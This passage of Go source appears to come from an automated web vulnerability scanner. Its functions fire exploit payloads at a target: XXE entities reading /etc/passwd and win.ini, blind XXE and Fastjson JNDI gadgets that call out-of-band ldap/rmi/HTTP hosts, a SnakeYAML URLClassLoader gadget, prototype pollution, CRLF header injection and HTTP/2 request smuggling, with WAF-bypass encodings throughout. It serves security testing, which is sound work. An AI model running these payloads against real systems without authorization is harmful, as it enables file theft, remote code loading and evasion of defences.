package validators

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"
	"unicode/utf16"

	"github.com/Autumn-27/artex/opsec"
	"github.com/Autumn-27/artex/payload"
	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
	"golang.org/x/net/proxy"
)

var reXXEBase64Run = regexp.MustCompile(`[A-Za-z0-9+/]{16,}={0,2}`)

func hasXXEFileDisclosure(baseBody, body string) bool {
	if reTraversalPasswd.MatchString(body) && !reTraversalPasswd.MatchString(baseBody) {
		return true
	}
	for _, b64 := range reXXEBase64Run.FindAllString(body, 64) {
		if strings.Contains(baseBody, b64) {
			continue
		}
		if dec, err := base64.StdEncoding.DecodeString(b64); err == nil && reTraversalPasswd.Match(dec) {
			return true
		}
	}
	return false
}

// RunXXE probes classic external ENTITY file read and blind OOB DTD callbacks across XML/query/body inputs.
func RunXXE(ctx context.Context, client *http.Client, targetURL, param, token string, oob SSRFOOB, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	if spec.ParamIn == "" {
		spec.ParamIn = "xml"
	}
	var probes []ProbeResult
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	if reTraversalPasswd.MatchString(baseBody) {
		return &Result{Class: "xxe", Verdict: VerdictFail, Token: token, Note: "基线响应已包含敏感文件特征"}
	}

	inband := []struct {
		name string
		xml  string
	}{
		{
			"xxe_file_passwd",
			`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE artex [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><v>&xxe;</v></root>`,
		},
		{
			"xxe_file_win",
			`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE artex [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root><v>&xxe;</v></root>`,
		},
		{
			"xxe_php_filter",
			`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE artex [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><root><v>&xxe;</v></root>`,
		},
		{
			"xxe_php_filter_win",
			`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE artex [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=c:/windows/win.ini">]><root><v>&xxe;</v></root>`,
		},
		{
			"xxe_xinclude_passwd",
			`<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>`,
		},
		{
			"xxe_svg_entity",
			`<?xml version="1.0" standalone="yes"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`,
		},
	}
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	for _, xp := range inband {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, xp.xml, spec)
		if err != nil {
			continue
		}
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		hit := hasXXEFileDisclosure(baseBody, body)
		probes = append(probes, ProbeResult{
			Name:     xp.name,
			Injected: xp.xml,
			Hit:      hit,
			Detail:   verdictText(hit, "XXE 实体解析返回本地敏感文件内容", "未触发实体回显"),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("xxe", token, probes, "in-band XXE file disclosure"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if wafBlocked {
		utf16XML := `<?xml version="1.0" encoding="UTF-16BE"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`
		u16 := utf16.Encode([]rune(utf16XML))
		utf16BE := make([]byte, 2+len(u16)*2)
		utf16BE[0], utf16BE[1] = 0xFE, 0xFF
		for i, w := range u16 {
			utf16BE[2+i*2] = byte(w >> 8)
			utf16BE[2+i*2+1] = byte(w)
		}
		st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, string(utf16BE), withBypassHeaders(spec, map[string]string{"Content-Type": "text/xml; charset=utf-16be"}))
		if err == nil {
			trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
			hit := hasXXEFileDisclosure(baseBody, body)
			probes = append(probes, ProbeResult{
				Name: "xxe_utf16_waf_bypass", Injected: "UTF-16BE XXE", Hit: hit,
				Detail: verdictText(hit, "WAF 绕过（UTF-16BE 编码）XXE 命中", "WAF 变体未命中"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("xxe", token, probes, "WAF bypass XXE confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
			}
		}
	}

	if oob.Base != "" && oob.WaitOOB != nil {
		oobURL := oob.Base + "/" + token
		blindXXE := fmt.Sprintf(`<?xml version="1.0"?><!DOCTYPE a [<!ENTITY %% e SYSTEM "%s">%%e;]><a/>`, oobURL)
		_, _, _, _, _ = doSpecProbe(ctx, client, targetURL, param, blindXXE, spec)
		for _, alt := range oob.AltBases {
			alt = strings.TrimSpace(alt)
			if alt == "" {
				continue
			}
			altURL := alt
			if (strings.HasPrefix(alt, "http://") || strings.HasPrefix(alt, "https://")) && !strings.Contains(alt, token) {
				altURL = strings.TrimRight(alt, "/") + "/" + token
			}
			altXXE := fmt.Sprintf(`<?xml version="1.0"?><!DOCTYPE a [<!ENTITY %% e SYSTEM "%s">%%e;]><a/>`, altURL)
			_, _, _, _, _ = doSpecProbe(ctx, client, targetURL, param, altXXE, spec)
		}
		wait := oob.Wait
		if wait <= 0 {
			wait = 6 * time.Second
		}
		hit := oob.WaitOOB(token, wait)
		probes = append(probes, ProbeResult{
			Name:     "xxe_oob_dtd",
			Injected: oobURL,
			Hit:      hit,
			Detail:   verdictText(hit, "盲 XXE 外部 DTD 发起 OOB 回连命中", "OOB 渠道未捕获到外部实体回连"),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("xxe", token, probes, "OOB blind XXE confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	return finalizeResultTelemetry(joinProbes("xxe", token, probes, oob.Note), spec, wafBlocked, rateLimited, retryAfterMs)
}

// RunDeserialization probes PHP unserialize error/wake markers, unsafe YAML constructor leakage, and Java gadget/base64 stack errors.
func RunDeserialization(ctx context.Context, client *http.Client, targetURL, param, token string, oob SSRFOOB, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	lowBase := strings.ToLower(baseBody)

	payloads := []struct {
		name        string
		value       string
		contentType string
		cookieName  string
		sigs        []string
	}{
		{"php_unserialize_err", `O:8:"stdClass":1:{s:5:"artex";s:8:"` + token + `";}`, "", "", []string{"unserialize()", "__wakeup", "__destruct"}},
		{"java_serial_magic", base64.StdEncoding.EncodeToString([]byte{0xac, 0xed, 0x00, 0x05, 0x73, 0x72, 0x00, 0x04, 't', 'e', 's', 't'}), "application/x-java-serialized-object", "", []string{"objectinputstream", "classnotfoundexception", "invalidclassexception", "invalidstreamheader", "streamcorruptedexception"}},
		{"python_pickle_yaml", "!!python/object/apply:str ['" + token + "']", "application/x-yaml", "", []string{"yaml.constructor", "constructorerror", "could not determine a constructor"}},
		{"snakeyaml_scriptengine", "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\"http://127.0.0.1:9/" + token + "\"]]]]", "application/x-yaml", "", []string{"yaml.constructor", "constructorerror", "java.lang.classnotfoundexception", "cannot construct instance"}},
		{"fastjson_autotype", `{"@type":"java.net.Inet4Address","val":"` + token + `.invalid"}`, "application/json", "", []string{"autotype is not support", "com.alibaba.fastjson", "supportautotype"}},
		{"jackson_enable_default_typing", `["org.springframework.context.support.ClassPathXmlApplicationContext","http://127.0.0.1:9/` + token + `.xml"]`, "application/json", "", []string{"invalidtypeidexception", "com.fasterxml.jackson.databind", "cannot construct instance"}},
		{"kryo_hessian_marker", `{"__type":"com.esotericsoftware.kryo.Kryo","val":"` + token + `"}`, "application/json", "", []string{"kryoexception", "com.caucho.hessian.io", "hessianprotocol"}},
		{"shiro_rememberme_oracle", base64.StdEncoding.EncodeToString([]byte{0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15}), "", "rememberMe", []string{"rememberme=deleteme", "apache.shiro"}},
	}
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	shiroDetected := false
	for _, dp := range payloads {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		probeSpec := deriveSpec(spec, func(s *TargetSpec) {
			if dp.contentType != "" || dp.cookieName != "" {
				if s.Headers == nil {
					s.Headers = map[string]string{}
				}
				if dp.contentType != "" {
					setHeaderCI(s.Headers, "Content-Type", dp.contentType)
				}
				if dp.cookieName != "" {
					mergeCookieHeader(s.Headers, dp.cookieName, dp.value)
				}
			}
		})
		st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, dp.value, probeSpec)
		if err != nil {
			continue
		}
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		lowBody := strings.ToLower(body)
		if hdr != nil {
			for _, sc := range hdr.Values("Set-Cookie") {
				lowBody += " " + strings.ToLower(sc)
			}
		}
		matched := false
		if !strings.Contains(body, dp.value) {
			for _, sig := range dp.sigs {
				sLow := strings.ToLower(sig)
				if strings.Contains(lowBody, sLow) && !strings.Contains(lowBase, sLow) {
					matched = true
					break
				}
			}
		}
		if dp.name == "shiro_rememberme_oracle" {
			if matched {
				shiroDetected = true
			}
			probes = append(probes, ProbeResult{
				Name:     dp.name,
				Injected: dp.value,
				Hit:      false,
				Detail:   verdictText(matched, "检测到 Apache Shiro 框架指纹 (rememberMe=deleteMe)，需进一步密钥/OOB确认反序列化执行", "未观测到 Shiro 指纹"),
			})
			continue
		}
		probes = append(probes, ProbeResult{
			Name:     dp.name,
			Injected: dp.value,
			Hit:      matched,
			Detail:   verdictText(matched, "触发目标反序列化解析异常/类型解析栈特征", "未观测到反序列化解析特征"),
		})
		if matched {
			return finalizeResultTelemetry(joinProbes("deserialization", token, probes, "deserialization parser reaction confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if oob.Base != "" && oob.WaitOOB != nil {
		oobURL := oob.Base + "/" + token
		jndiFastjson := `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"` + oobURL + `","autoCommit":true}`
		_, _, _, _, _ = doSpecProbe(ctx, client, targetURL, param, jndiFastjson, spec)
		for _, alt := range oob.AltBases {
			if strings.HasPrefix(alt, "ldap://") || strings.HasPrefix(alt, "rmi://") {
				altPayload := `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"` + alt + `","autoCommit":true}`
				_, _, _, _, _ = doSpecProbe(ctx, client, targetURL, param, altPayload, spec)
			}
		}
		wait := oob.Wait
		if wait <= 0 {
			wait = 6 * time.Second
		}
		if oob.WaitOOB(token, wait) {
			probes = append(probes, ProbeResult{
				Name:     "deser_jndi_oob",
				Injected: jndiFastjson,
				Hit:      true,
				Detail:   "Fastjson/JNDI payload triggered OOB callback",
			})
			return finalizeResultTelemetry(joinProbes("deserialization", token, probes, "OOB deserialization gadget callback"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenDeser := map[string]bool{}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			batch := adaptiveWAFPayloadsWave("deserialization", spec, token, "", wave, seenDeser)
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			for _, av := range batch {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				pSpec := spec
				if strings.HasPrefix(strings.TrimSpace(av), "{") || strings.HasPrefix(strings.TrimSpace(av), "[") {
					pSpec = withBypassHeaders(spec, map[string]string{"Content-Type": "application/json; charset=utf-8"})
				}
				st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, av, pSpec)
				if err != nil {
					continue
				}
				trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
				lowBody := strings.ToLower(body)
				hit := !strings.Contains(body, av) &&
					((strings.Contains(lowBody, "autotype") && !strings.Contains(lowBase, "autotype")) ||
						(strings.Contains(lowBody, "fastjson") && !strings.Contains(lowBase, "fastjson")) ||
						(strings.Contains(lowBody, "yaml.constructor") && !strings.Contains(lowBase, "yaml.constructor")) ||
						(strings.Contains(lowBody, "invalidtypeidexception") && !strings.Contains(lowBase, "invalidtypeidexception")))
				probes = append(probes, ProbeResult{
					Name: "deser_waf_bypass", Injected: av, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应反序列化变体特征命中", "WAF 变体未命中"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("deserialization", token, probes, "WAF bypass deserialization confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
				}
			}
		}
	}
	r := joinProbes("deserialization", token, probes, oob.Note)
	if shiroDetected && r.Verdict != VerdictPass {
		r.Verdict = VerdictWarn
		r.Marker = ""
		r.Note = "检测到 Apache Shiro rememberMe=deleteMe 指纹，需进一步密钥/gadget 验证确认反序列化执行"
	}
	return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs)
}

// RunPrototypePollution probes JavaScript/Node __proto__ and constructor.prototype pollution via JSON bodies & query paths.
func RunPrototypePollution(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	if strings.Contains(baseBody, "artexPp"+token) {
		return &Result{Class: "prototype_pollution", Verdict: VerdictFail, Token: token, Note: "基线响应已包含污染标记"}
	}

	candidates := []struct {
		name  string
		spec  TargetSpec
		pName string
		val   string
	}{
		{
			"query_proto_bracket",
			deriveSpec(spec, func(s *TargetSpec) { s.Method = http.MethodGet; s.ParamIn = "query"; s.RawQueryPreserve = true }),
			"__proto__[artexPp" + token + "]",
			"polluted_" + token,
		},
		{
			"query_constructor_proto",
			deriveSpec(spec, func(s *TargetSpec) { s.Method = http.MethodGet; s.ParamIn = "query"; s.RawQueryPreserve = true }),
			"constructor[prototype][artexPp" + token + "]",
			"polluted_" + token,
		},
		{
			"query_encoded_proto",
			deriveSpec(spec, func(s *TargetSpec) { s.Method = http.MethodGet; s.ParamIn = "query"; s.RawQueryPreserve = true }),
			"%5f%5fproto%5f%5f%5BartexPp" + token + "%5D",
			"polluted_" + token,
		},
		{
			"json_proto_merge",
			deriveSpec(spec, func(s *TargetSpec) { s.Method = http.MethodPost; s.ParamIn = "json" }),
			"__proto__.artexPp" + token,
			"polluted_" + token,
		},
		{
			"json_constructor_proto_merge",
			deriveSpec(spec, func(s *TargetSpec) { s.Method = http.MethodPost; s.ParamIn = "json" }),
			"constructor.prototype.artexPp" + token,
			"polluted_" + token,
		},
	}
	checkHit := func(status int, body string) bool {
		if strings.Contains(body, `"artexPp`+token+`"`) && strings.Contains(body, `"polluted_`+token+`"`) &&
			!strings.Contains(body, "__proto__") && !strings.Contains(body, "constructor") {
			return true
		}
		if status >= 200 && status < 300 {
			if _, body2, _, _, err2 := baselineForSpec(ctx, client, targetURL, deriveSpec(spec, func(s *TargetSpec) { s.Method = http.MethodGet; s.ParamIn = "query" })); err2 == nil {
				if strings.Contains(body2, "polluted_"+token) && strings.Contains(body2, "artexPp"+token) {
					return true
				}
			}
		}
		return false
	}
	wafBlocked := false
	rateLimited := false
	for _, c := range candidates {
		status, body, _, _, err := doSpecProbe(ctx, client, targetURL, c.pName, c.val, c.spec)
		if err != nil {
			continue
		}
		if status == http.StatusTooManyRequests {
			rateLimited = true
		}
		if isWAFBlockStatus(status) {
			wafBlocked = true
		}
		hit := checkHit(status, body)
		probes = append(probes, ProbeResult{
			Name:     c.name,
			Injected: c.pName + "=" + c.val,
			Hit:      hit,
			Detail:   verdictText(hit, "原型链键 artexPp 与污染值被合并并在响应中生效", "未观测到原型链属性污染回显"),
		})
		if hit {
			return finalizeResultFlags(joinProbes("prototype_pollution", token, probes, "prototype pollution verified"), wafBlocked, rateLimited)
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenPP := map[string]bool{}
		jsonVariants := []struct {
			ct   string
			body string
			name string
		}{
			{"application/merge-patch+json", `{"__proto__": {"artexPp` + token + `": "polluted_` + token + `"}}`, "proto_merge_patch_waf_bypass"},
			{"application/json", `{"\u005f\u005fproto\u005f\u005f":{"artexPp` + token + `":"polluted_` + token + `"}}`, "proto_json_unicode_key_bypass"},
			{"application/json", `{"constructor":{"prototype":{"artexPp` + token + `":"polluted_` + token + `"}}}`, "proto_json_constructor_bypass"},
		}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			waveAdded := 0
			if wave < len(jsonVariants) {
				jv := jsonVariants[wave]
				if !seenPP[jv.name] {
					seenPP[jv.name] = true
					waveAdded++
					jSpec := deriveSpec(spec, func(s *TargetSpec) {
						s.Method = http.MethodPost
						s.ParamIn = "header"
						s.BaseBody = jv.body
						if s.Headers == nil {
							s.Headers = map[string]string{}
						}
						setHeaderCI(s.Headers, "Content-Type", jv.ct)
					})
					st, body, _, _, err := doSpecProbe(ctx, client, targetURL, "", "", jSpec)
					if err == nil {
						if st == http.StatusTooManyRequests {
							rateLimited = true
						}
						hit := checkHit(st, body)
						probes = append(probes, ProbeResult{
							Name: jv.name, Injected: jv.body, Hit: hit,
							Detail: verdictText(hit, "JSON 原型链污染绕过 WAF 命中", "WAF 变体未命中"),
						})
						if hit {
							return finalizeResultFlags(joinProbes("prototype_pollution", token, probes, "WAF bypass prototype pollution verified"), wafBlocked, rateLimited)
						}
					}
				}
			}
			vendor := wafVendorOrGeneric(spec.WAFVendor)
			if wave >= 3 && vendor != "generic" {
				vendor = "generic"
			}
			for _, cand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
				VulnClass: "prototype_pollution",
				WAFVendor: vendor,
				Nonce:     token,
			}) {
				if cand.Payload == "" {
					continue
				}
				if cand.Context == "json" {
					key := "json:" + cand.Payload
					if seenPP[key] {
						continue
					}
					seenPP[key] = true
					waveAdded++
					jSpec := deriveSpec(spec, func(s *TargetSpec) {
						s.Method = http.MethodPost
						s.ParamIn = "header"
						s.BaseBody = cand.Payload
						if s.Headers == nil {
							s.Headers = map[string]string{}
						}
						setHeaderCI(s.Headers, "Content-Type", "application/merge-patch+json")
					})
					st, body, _, _, err := doSpecProbe(ctx, client, targetURL, "", "", jSpec)
					if err == nil {
						if st == http.StatusTooManyRequests {
							rateLimited = true
						}
						hit := checkHit(st, body)
						probes = append(probes, ProbeResult{
							Name: "pp_adaptive_json_" + cand.Technique, Injected: cand.Payload, Hit: hit,
							Detail: verdictText(hit, "自适应 JSON 原型链绕过命中", "WAF 变体未命中"),
						})
						if hit {
							return finalizeResultFlags(joinProbes("prototype_pollution", token, probes, "adaptive WAF bypass prototype pollution verified"), wafBlocked, rateLimited)
						}
					}
					continue
				}
				// Query-context candidates: split key=value BEFORE encoding so "=" delimiter is preserved.
				if k, v, ok := strings.Cut(cand.Payload, "="); ok {
					qEncs := []string{"", "double_url", "url_case_mix"}
					if enc := qEncs[wave%len(qEncs)]; enc != "" {
						if tp := payload.TransformWebPayload(v, enc); tp != "" {
							v = tp
						}
						if enc == "url_case_mix" {
							if tk := payload.TransformWebPayload(k, "url_case_mix"); tk != "" {
								k = tk
							}
						}
					}
					qPair := k + "=" + v
					if !seenPP["query:"+qPair] {
						seenPP["query:"+qPair] = true
						waveAdded++
						qSpec := deriveSpec(spec, func(s *TargetSpec) {
							s.Method = http.MethodGet
							s.ParamIn = "query"
							s.RawQueryPreserve = true
						})
						st, body, _, _, err := doSpecProbe(ctx, client, targetURL, k, v, qSpec)
						if err == nil {
							if st == http.StatusTooManyRequests {
								rateLimited = true
							}
							hit := checkHit(st, body)
							probes = append(probes, ProbeResult{
								Name: "pp_adaptive_query_" + cand.Technique, Injected: qPair, Hit: hit,
								Detail: verdictText(hit, "自适应 Query 原型链绕过命中", "WAF 变体未命中"),
							})
							if hit {
								return finalizeResultFlags(joinProbes("prototype_pollution", token, probes, "adaptive query prototype pollution verified"), wafBlocked, rateLimited)
							}
						}
					}
				}
			}
			if waveAdded == 0 {
				stagnant++
			} else {
				stagnant = 0
			}
		}
	}
	return finalizeResultFlags(joinProbes("prototype_pollution", token, probes, ""), wafBlocked, rateLimited)
}

// RunHTTPDesyncCRLF probes HTTP header/cookie CRLF response-splitting and raw H1/H2/h2c request smuggling.
func RunHTTPDesyncCRLF(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	spec.RawQueryPreserve = true
	var probes []ProbeResult
	canaryHdr := "X-Artex-CRLF"
	payloads := []string{
		"1%0d%0a" + canaryHdr + ": " + token,
		"1%0a" + canaryHdr + ": " + token,
		"1%0d%0aSet-Cookie: artex_crlf=" + token,
		"1%0aSet-Cookie: artex_crlf=" + token,
		"1\r\n" + canaryHdr + ": " + token,
		"1%E5%98%8A%E5%98%8D" + canaryHdr + ": " + token,
	}
	checkCRLFHeaderHit := func(hdr http.Header) bool {
		if hdr == nil {
			return false
		}
		if strings.TrimSpace(hdr.Get(canaryHdr)) == token {
			return true
		}
		for _, sc := range hdr.Values("Set-Cookie") {
			if strings.Contains(sc, "artex_crlf="+token) {
				return true
			}
		}
		return false
	}
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	if param != "" || len(spec.CustomPayloads) > 0 {
		for _, inj := range customPayloadsOf(spec, payloads) {
			if ctx != nil && ctx.Err() != nil {
				break
			}
			st, _, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
			trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
			if err != nil || hdr == nil {
				continue
			}
			hit := checkCRLFHeaderHit(hdr)
			probes = append(probes, ProbeResult{
				Name:     "crlf_header_split",
				Injected: inj,
				Hit:      hit,
				Detail:   verdictText(hit, "响应头/Set-Cookie 成功注入可控字段 "+token, "响应头未受 CRLF 控制"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("crlf", token, probes, "CRLF response header injection confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
			}
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 && param != "" {
		seenCRLF := map[string]bool{
			"1%250d%250a" + canaryHdr + ": " + token:         true,
			"1%e5%98%8a%e5%98%8d" + canaryHdr + ": " + token: true,
		}
		crlfWAF := []string{"1%250d%250a" + canaryHdr + ": " + token, "1%e5%98%8a%e5%98%8d" + canaryHdr + ": " + token}
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			batch := adaptiveWAFPayloadsWave("crlf", spec, token, canaryHdr+": "+token, wave, seenCRLF)
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			crlfWAF = append(crlfWAF, batch...)
		}
		for _, inj := range crlfWAF {
			if ctx != nil && ctx.Err() != nil {
				break
			}
			st, _, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
			if err != nil || hdr == nil {
				continue
			}
			trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
			hit := checkCRLFHeaderHit(hdr)
			probes = append(probes, ProbeResult{
				Name: "crlf_waf_bypass", Injected: inj, Hit: hit,
				Detail: verdictText(hit, "WAF 绕过二次编码/Unicode CRLF 响应头注入命中", "WAF 变体未命中"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("crlf", token, probes, "WAF bypass CRLF confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
			}
		}
	}

	// Raw-wire HTTP/1.1 CL.TE / TE.CL / obfuscated TE / Upgrade: h2c + HTTP/2 H2.TE / H2.CL / Header-CRLF desync probes.
	if hitProbe, hitNote := probeHTTP11RequestSmuggling(ctx, client, targetURL, &probes); hitProbe {
		return finalizeResultTelemetry(joinProbes("crlf", token, probes, hitNote), spec, wafBlocked, rateLimited, retryAfterMs)
	}
	if hitH2, hitH2Note := probeHTTP2RequestSmuggling(ctx, client, targetURL, token, &probes); hitH2 {
		return finalizeResultTelemetry(joinProbes("crlf", token, probes, hitH2Note), spec, wafBlocked, rateLimited, retryAfterMs)
	}
	return finalizeResultTelemetry(joinProbes("crlf", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
}

type ctxDialerWrapper struct {
	ctx  context.Context
	dial func(context.Context, string, string) (net.Conn, error)
}

func (w ctxDialerWrapper) Dial(network, addr string) (net.Conn, error) {
	return w.dial(w.ctx, network, addr)
}

type transportUnwrapper interface {
	Unwrap() http.RoundTripper
}

func unwrapHTTPTransport(rt http.RoundTripper) *http.Transport {
	for rt != nil {
		if tr, ok := rt.(*http.Transport); ok && tr != nil {
			return tr
		}
		if uw, ok := rt.(transportUnwrapper); ok {
			next := uw.Unwrap()
			if next == rt {
				break
			}
			rt = next
			continue
		}
		if tr := opsec.UnwrapTransport(rt); tr != nil {
			return tr
		}
		break
	}
	return nil
}

func dialDesyncConnWithALPN(ctx context.Context, client *http.Client, u *url.URL, nextProtos []string) (net.Conn, error) {
	port := u.Port()
	if port == "" {
		if strings.EqualFold(u.Scheme, "https") {
			port = "443"
		} else {
			port = "80"
		}
	}
	addr := net.JoinHostPort(u.Hostname(), port)
	var dialFn func(context.Context, string, string) (net.Conn, error)
	var proxyFn func(*http.Request) (*url.URL, error)
	if client != nil {
		if tr := unwrapHTTPTransport(client.Transport); tr != nil {
			if tr.DialContext != nil {
				dialFn = tr.DialContext
			}
			proxyFn = tr.Proxy
		}
	}
	if dialFn == nil {
		var d net.Dialer
		dialFn = d.DialContext
	}
	var rawConn net.Conn
	var err error
	if proxyFn != nil {
		if proxyURL, pErr := proxyFn(&http.Request{URL: u}); pErr == nil && proxyURL != nil {
			pScheme := strings.ToLower(proxyURL.Scheme)
			pPort := proxyURL.Port()
			if pPort == "" {
				switch pScheme {
				case "https":
					pPort = "443"
				case "socks5", "socks5h":
					pPort = "1080"
				default:
					pPort = "8080"
				}
			}
			proxyAddr := net.JoinHostPort(proxyURL.Hostname(), pPort)
			if pScheme == "socks5" || pScheme == "socks5h" {
				var auth *proxy.Auth
				if proxyURL.User != nil {
					pw, _ := proxyURL.User.Password()
					auth = &proxy.Auth{User: proxyURL.User.Username(), Password: pw}
				}
				sDialer, sErr := proxy.SOCKS5("tcp", proxyAddr, auth, ctxDialerWrapper{ctx: ctx, dial: dialFn})
				if sErr != nil {
					return nil, sErr
				}
				rawConn, err = sDialer.Dial("tcp", addr)
			} else {
				pConn, dErr := dialFn(ctx, "tcp", proxyAddr)
				if dErr != nil {
					return nil, dErr
				}
				if pScheme == "https" {
					tConn := tls.Client(pConn, &tls.Config{ServerName: proxyURL.Hostname(), InsecureSkipVerify: true})
					if hErr := tConn.HandshakeContext(ctx); hErr != nil {
						_ = pConn.Close()
						return nil, hErr
					}
					pConn = tConn
				}
				connectReq := "CONNECT " + addr + " HTTP/1.1\r\nHost: " + addr + "\r\n"
				if proxyURL.User != nil {
					pw, _ := proxyURL.User.Password()
					cred := base64.StdEncoding.EncodeToString([]byte(proxyURL.User.Username() + ":" + pw))
					connectReq += "Proxy-Authorization: Basic " + cred + "\r\n"
				}
				connectReq += "\r\n"
				if _, wErr := io.WriteString(pConn, connectReq); wErr != nil {
					_ = pConn.Close()
					return nil, wErr
				}
				resp, rErr := http.ReadResponse(bufio.NewReader(pConn), &http.Request{Method: http.MethodConnect})
				if rErr != nil {
					_ = pConn.Close()
					return nil, rErr
				}
				_ = resp.Body.Close()
				if resp.StatusCode != http.StatusOK {
					_ = pConn.Close()
					return nil, fmt.Errorf("proxy CONNECT returned HTTP %d", resp.StatusCode)
				}
				rawConn = pConn
			}
		}
	}
	if rawConn == nil && err == nil {
		rawConn, err = dialFn(ctx, "tcp", addr)
	}
	if err != nil {
		return nil, err
	}
	if strings.EqualFold(u.Scheme, "https") {
		tlsConn := tls.Client(rawConn, &tls.Config{
			ServerName:         u.Hostname(),
			InsecureSkipVerify: true,
			NextProtos:         nextProtos,
		})
		if err := tlsConn.HandshakeContext(ctx); err != nil {
			_ = rawConn.Close()
			return nil, err
		}
		return tlsConn, nil
	}
	return rawConn, nil
}

func dialHTTP11DesyncConn(ctx context.Context, client *http.Client, u *url.URL) (net.Conn, error) {
	return dialDesyncConnWithALPN(ctx, client, u, []string{"http/1.1"})
}

func probeHTTP2RequestSmuggling(ctx context.Context, client *http.Client, targetURL, token string, probes *[]ProbeResult) (bool, string) {
	u, err := url.Parse(targetURL)
	if err != nil || !strings.EqualFold(u.Scheme, "https") || u.Hostname() == "" {
		return false, ""
	}
	reqPath := u.RequestURI()
	if reqPath == "" {
		reqPath = "/"
	}
	type h2Case struct {
		name     string
		injected string
		note     string
		probeFn  func() bool
	}
	runH2Session := func(sendFn func(*http2.Framer) error, checkHeaders func(http.Header) bool) bool {
		dialCtx, cancel := context.WithTimeout(ctx, 4*time.Second)
		defer cancel()
		conn, err := dialDesyncConnWithALPN(dialCtx, client, u, []string{"h2"})
		if err != nil {
			return false
		}
		defer conn.Close()
		if tc, ok := conn.(*tls.Conn); ok && tc.ConnectionState().NegotiatedProtocol != "h2" {
			return false
		}
		_ = conn.SetDeadline(time.Now().Add(4 * time.Second))
		if _, err := io.WriteString(conn, http2.ClientPreface); err != nil {
			return false
		}
